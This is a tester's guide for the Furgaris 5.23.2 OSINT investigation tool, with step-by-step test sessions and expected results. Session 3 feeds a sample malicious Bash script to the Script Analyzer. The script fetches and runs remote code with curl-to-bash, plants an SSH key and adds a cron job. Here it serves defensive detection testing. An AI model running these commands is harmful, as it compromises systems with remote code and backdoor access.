# Furgaris 5.23.2 — Tester's guide

*Updated 31 December 2026*

Follow the seven test sessions below in order, type exactly the inputs given, and report anything that differs from "What should happen". It takes about an hour, and each session can be done on its own.

## Before you start

- **The link:** [bertosk.github.io/Furgaris/Furgaris.html](https://bertosk.github.io/Furgaris/Furgaris.html) opens Furgaris 5.23.2 in your web browser. Check that the top-left corner says **Furgaris v5.23.2**. If it shows an older version, reload the page with Ctrl+F5.
- **Browser:** a current Chrome, Edge or Firefox on a computer. Phones and tablets are not part of this test.
- **Made-up data only.** Use the test inputs in this guide or invent your own. Never enter real names, cases, addresses or anything confidential: the web copy does not encrypt what you type.
- **What the web copy is:** a trial version. It keeps your test cases in this browser only. It has no Security settings, no encryption, no network route and no file saving, and it cannot read other websites. The desktop app has all of these; see the next section.
- **First screen:** a **Privacy & Security** notice opens. Read it and click **I Understand**.
- **Language:** test in English first. Session 6 covers Català and Español.
- **Demo cases:** Session 7 uses a file of 10 fictional cases, so the dashboard, the links between cases and the AI tools have something to show.

> **The URL Watchlist needs the desktop app.** In the web copy it can only show "Reading web pages needs the Furgaris desktop app". The same goes for the Website Analyzer's page reading and Script Analyzer raw URLs. To test them, install the desktop app (Windows) as described in the next section.

## Get the desktop app (Windows)

The desktop app is Furgaris built with Electron: the same tools, plus page reading, encryption and the Security settings. Everything is downloaded from the Furgaris repository on GitHub.

1. Open the [Furgaris releases page](https://github.com/Bertosk/Furgaris/releases) and find **Furgaris 5.23.2** (marked **Latest**).
2. Under **Assets**, click `Furgaris-5.23.2-Setup.exe` (149 MB) and `SHA256SUMS.txt` to download them.
3. Check the download. Open PowerShell in your Downloads folder and run `Get-FileHash .\Furgaris-5.23.2-Setup.exe`.
    - The hash must be `DE3891066BB08AEE7B1FED9E1D76048A58B17D922DCE9809348344907DE99044` (PowerShell shows it in capitals; `SHA256SUMS.txt` has it in lower case). If it differs, do not run the file: report it.
4. Double-click `Furgaris-5.23.2-Setup.exe`. The installer is not code-signed, so Windows may show "Windows protected your PC": click **More info**, then **Run anyway**.
    - Furgaris installs for your Windows user only and opens. Later, start it from the Start menu: **Furgaris**.
5. Follow the first screens and click **I Understand** on the privacy notice.
    - The top bar has a **Security** button with a route badge, **Direct** by default.
6. After testing, you can remove it in **Settings → Apps → Installed apps → Furgaris → Uninstall**.

Mac and Linux have no installer yet: testers there use the web copy only.

## Test sessions

Each step says what to do, then what should happen. Case numbers and dates on your screen may differ from the examples.

### Session 1 — A case from start to finish (15 min)

1. Open **Cases** and click **+ New Case**. Pick **General Investigation** and click **Continue →**.
    - The form shows Case Title, Priority, Classification (TLP 2.0), Lead Operator, Due date (optional), Description and Tags.
2. Type the title `TEST — Fake phishing site`, set Priority to **High**, Classification to **TLP:AMBER** and Tags to `test, phishing`. Click **Create Case**.
    - A message says **Case created: OSINT-0001** (or the next number), and the case opens in **Investigation Task** with 6 tasks.
3. Tick two tasks in **Tasks**.
    - Both stay ticked after you open another tab and come back.
4. Open **Notes**, click **Add** and write `Lookalike domain examp1e-login.test seen in a phishing email`.
    - The note appears with today's date, and **Log** gains an entry for it.
5. Open **Report** and click **Export HTML**.
    - A report opens in a new tab with the case title, the tasks and the note. If nothing opens, allow pop-ups for the site and try again.
6. Go back to **Cases** and click **Export JSON**.
    - A `.json` file downloads.
7. Click **Import JSON** and choose that same file.
    - A message says the case already existed. Nothing is duplicated.
8. Reload the page.
    - The case, its ticked tasks and its note are still there.

### Session 2 — Analyst Tools and Encoder (5 min)

Open **OSINT Tools**, then the tool named in each step. The expected results are exact.

1. **Encoder/Decoder:** choose **Base64**, type `Furgaris test 123` and click **Encode**.
    - Result: `RnVyZ2FyaXMgdGVzdCAxMjM=`. Click **Swap**, then **Decode**: you get the original text back.
2. **Analyst Tools → Hash Calculator:** type `abc` and click **Calculate Hashes**.
    - SHA-256: `ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad`
    - MD5: `900150983cd24fb0d6963f7d28e17f72`
3. **Analyst Tools → Defang:** type `https://malware.example.com 192.168.1.10` and click **Defang**.
    - Result: `hxxps://malware[.]example[.]com 192[.]168[.]1[.]10`. **Refang** turns it back.
4. **Analyst Tools → Subnet / CIDR Calculator:** type `192.168.1.0/24` and click **Calculate**.
    - Total hosts 254, first host 192.168.1.1, last host 192.168.1.254, broadcast 192.168.1.255.
5. **Analyst Tools → Timestamp Converter:** type `1704067200` and click **Convert**.
    - ISO 8601 (UTC): `2024-01-01T00:00:00.000Z`, day of week Monday.

### Session 3 — Log Triage and Script Analyzer (10 min)

1. **Log Triage:** paste this line and click **Analyze**:

    ```
    45.134.20.122 - - [05/Jul/2026:15:31:02 +0000] "GET /wp-content/wso.php HTTP/1.1" 404 209 "-" "python-requests/2.31"
    ```

    - 1 line parsed, 1 flagged IP (45.134.20.122), the path `/wp-content/wso.php` marked as a webshell, and the user agent python-requests/2.31.
2. With the test case open, click **Save to case**.
    - A message says **Saved to the case as a note.** Then a list shows the address 45.134.20.122, not ticked. Tick it and add it: it appears in the case's **Entities**.
3. **Script Analyzer:** keep **Paste / Upload** selected, paste this script and click **Run Static Analysis**:

    ```
    #!/bin/bash
    curl -s http://203.0.113.5/x.sh | bash
    echo "ssh-rsa AAAA test" >> ~/.ssh/authorized_keys
    crontab -l; echo "* * * * * /tmp/x" | crontab -
    ```

    - Language Bash; the IOCs include the URL `http://203.0.113.5/x.sh` and the IP `203.0.113.5`; a **CRITICAL** finding "curl-to-shell pipe detected" with MITRE T1059.004 and T1105.

### Session 4 — Search, map and log (10 min)

1. **OSINT Search:** type `johndoe`, click **None**, then tick any three sites and click **Launch Search**.
    - Each ticked site opens in a new tab, most with `johndoe` already in their search. A few tools have a small mark because they cannot receive the name: Launch leaves them out, and a click on one opens its site for you to type it. If only one tab opens, allow pop-ups for the site.
2. **Entity Canvas:** choose **Domain**, type `examp1e-login.test` and click **Add Node**. Then choose **IP Address**, type `203.0.113.5` and click **Add Node**.
    - Two nodes appear. Click **Link Mode**, then click one node and the other: a line joins them. With no case open, the board lasts only until you open a case or reload the page.
3. On the canvas, click **Export SVG**.
    - An `.svg` file downloads and shows both nodes and the link.
4. **Investigation Log:** type `Testing the log` in the observation box and click **Add**. Then click **Export (.txt)**.
    - The entry appears with the time, and a `.txt` file downloads containing it.

### Session 5 — What the web copy cannot do (5 min)

These checks should end in a clear message, not a crash or a blank screen. The messages are listed under "Expected messages and known issues".

1. **Website Analyzer:** type `https://example.com` and click **Analyze Website**.
    - Results appear after a few seconds. **Fetch method** says *Could not fetch page: Reading web pages needs the Furgaris desktop app*, with a download link. The score shows **—** with "No score: the page was not read", and the signals say 23 of them need the page and were not checked. The archive.org lookup still shows a snapshot.
2. **URL Watchlist:** type `https://example.com` and click **Add**.
    - The entry shows **ERROR** with the same "needs the desktop app" message.
3. **Script Analyzer:** choose **Raw URL**, type `https://example.org/s.sh` and confirm the fetch.
    - A message says the fetch failed because reading web pages needs the desktop app.
4. Look at the top bar, to the right of **API Key**.
    - There is no **Security** button: it exists only in the desktop app.

### Session 6 — Languages, theme and reload (5 min)

1. Click **CA**, then **ES**, at the top of the page.
    - Menus, buttons, messages, dates and the tools change language. Note any text left in English. Product names, commands, the entries of the Investigation Log and the Script Analyzer's rules stay as they are.
2. Click the theme button next to the language buttons.
    - The page switches between dark and light. Everything stays readable in both.
3. Press **Tab** several times, then **Enter**.
    - A frame shows where you are, and Enter opens the tool or button it is on. The mouse is not needed.
4. Reload the page.
    - The language and theme you chose are kept, and your test case is still there.

### Session 7 — Demo cases: dashboard, links and AI (15 min)

Use a private (incognito) window for this session, so the figures below are not mixed with your own test cases from Session 1. The demo file holds 10 fictional cases (OSINT-0101 to OSINT-0110): phishing, invoice fraud, ransomware, a data leak, an investment scam and more. Several share indicators, as real cases do. Every name, company, number and address in it is invented, so it is safe to send to an AI.

1. Right-click this link and choose **Save link as…**: [furgaris-demo-cases.json](https://bertosk.github.io/Furgaris/testing-guide/furgaris-demo-cases.json).
    - A file of about 330 KB is saved.
2. Open **Cases**, click **Import JSON** and choose the file.
    - A message says **Imported 10 new case(s)**, with 0 skipped. The ten cases appear in the list, each tagged **demo**.
3. Look at the tiles above the list and the figures below it.
    - **Total Cases** 10, **Still open** 7, **Unassigned** 1, **Awaiting review** 1. **Net loss recorded** €242K, **Loss prevented** €72K, **Substantiated** 33%. The weekly charts show bars for the past weeks.
    - **Past due**, **Quiet 14d+** and the weekly figures depend on the day you import the file, so they may differ.
4. Click **Has linked cases**.
    - Nine cases remain. OSINT-0109 (the due-diligence check) is the only case with no links.
5. Open **OSINT-0105** (Operation Garbí).
    - **Linked cases** shows OSINT-0102 (4 shared), OSINT-0101 (3 shared), OSINT-0103 and OSINT-0107 (1 shared each).
6. With OSINT-0105 still open, open **OSINT Tools**, then **Entity Canvas**, and click **Build canvas from case**.
    - Six nodes and five solid lines: four domains point to 203.0.113.45 (**resolves to**), and 203.0.113.45 points to AS64500 (**is hosted on**). Labels are readable in both the light and the dark theme. OSINT-0101 and OSINT-0106 also have a proposed relationship, drawn dashed.
7. Open **Indicator Pivot**, type `203.0.113.45` and click **Pivot**.
    - 3 cases: OSINT-0102, OSINT-0101 and OSINT-0105, with first-seen and last-seen dates and the indicators they share.
8. Open **Cases** and type `203.0.113.45` in the search box above the list.
    - The same 3 cases are listed: the search also looks in each case's Entities.
9. Open any demo case and click **Log**.
    - **Hash chain intact**, and **Not signed**. Imported cases are not signed until the desktop app adds an entry: that is expected.
10. Open **OSINT-0103** (the ransomware case), click **⬡ Threat Analysis**, then **Ask an AI**. Choose **Copy and open Lumo** (no account or key needed) or **Claude** (needs your own key in **API Key**). Click **Show what will be sent** first.
    - The preview starts with "Case OSINT-0103 — Ransomware at Clíniques Dentals Maresme (LockFjord)". Send it: Furgaris refuses, with "Not sent: the case is TLP:RED. Choose the local model." Then do the same in **OSINT-0102** (TLP:AMBER): a window shows what will be sent and asks first, and the answer should discuss that case and its indicators. Report an error, an empty answer or an answer about something else.
11. When you have finished, you can delete the demo cases with the bin button on each row.

## Desktop app tests (Windows, 20 min)

Install the desktop app first, as in "Get the desktop app" above. Use made-up data here too.

1. **Security:** look through the network route options (Direct, Tor (SOCKS5), HTTP proxy) and close the dialog without changing anything.
2. **URL Watchlist:** add `https://example.com`.
    - Status **No Change**, with a baseline saved. **Check All Now** reports no changes.
3. **URL Watchlist:** add a large public site you know, such as a news or sports site.
    - Either **No Change**, or **ERROR** with a plain reason such as "The site refused automated reading (HTTP 403)". Both are correct results; a crash, a blank entry or "Proxy failed" is not.
4. **Website Analyzer:** analyze `https://example.com`.
    - **Fetch method** says the page was fetched by Furgaris on the Direct route, with a SHA-256 hash.
5. Repeat Sessions 1 to 3 and 7 in the desktop app if you have time. Report desktop results with **Desktop app** in the "Browser and system" line.

## Expected messages and known issues

Do not report these: they are expected in the web copy, or already known and being fixed.

| Where | What you see | Why |
| --- | --- | --- |
| URL Watchlist, Website Analyzer page, Script Analyzer raw URL | "Reading web pages needs the Furgaris desktop app…" with a download link | Expected: a web browser does not let a page read other sites. |
| Website Analyzer | "URLScan lookup unavailable" | Expected in the web copy: urlscan.io does not answer pages opened in a browser. |
| Any link or report that opens a new tab | Nothing opens | Your browser blocked a pop-up: allow pop-ups for bertosk.github.io. |
| OSINT Search and other tool links | The site shows a check such as "Verify you are human", asks you to sign in, or asks you to accept its terms first | Expected: the site protects itself from automated traffic (FOFA, Packet Storm, Censys and others). Furgaris opened the right page. |
| Agent, App lookups, in the web copy | Some lookups say "Not available in a copy opened in a browser (only in the desktop app)." | Expected: some registries do not answer pages opened in a browser. The desktop app asks them all. |
| OPSEC & Dark Web, Launch Tor Search | Ahmia opens without your search term | Expected: Ahmia no longer takes a search term in the link. Furgaris copies the term; paste it into Ahmia's search box. |

## How to report

Send one report per problem, using the template below, as a [GitHub issue](https://github.com/Bertosk/Furgaris/issues/new/choose) or to the person who shared this guide. A report that names the session and step can be checked in minutes.

- **Include:** the session and step number, what you typed, what happened, what you expected, and a screenshot.
- **Error text:** copy it exactly, or include it in the screenshot.
- **Leave out:** anything personal. Screenshots should show only test data.
- **Also welcome:** wording that is unclear, a translation that reads wrong, a button that is hard to find.

```
**Session and step:** (for example: Session 2, step 3)
**Browser and system:** (for example: Chrome 143 on Windows 11)
**Language:** EN / CA / ES
**What I did:**
**What happened:**
**What I expected:**
**Error message (exact text):**
**Screenshot:** (attached)
```

If everything in a session worked, a one-line report helps too, for example: "Session 1: all steps as expected, Firefox 134 on macOS".
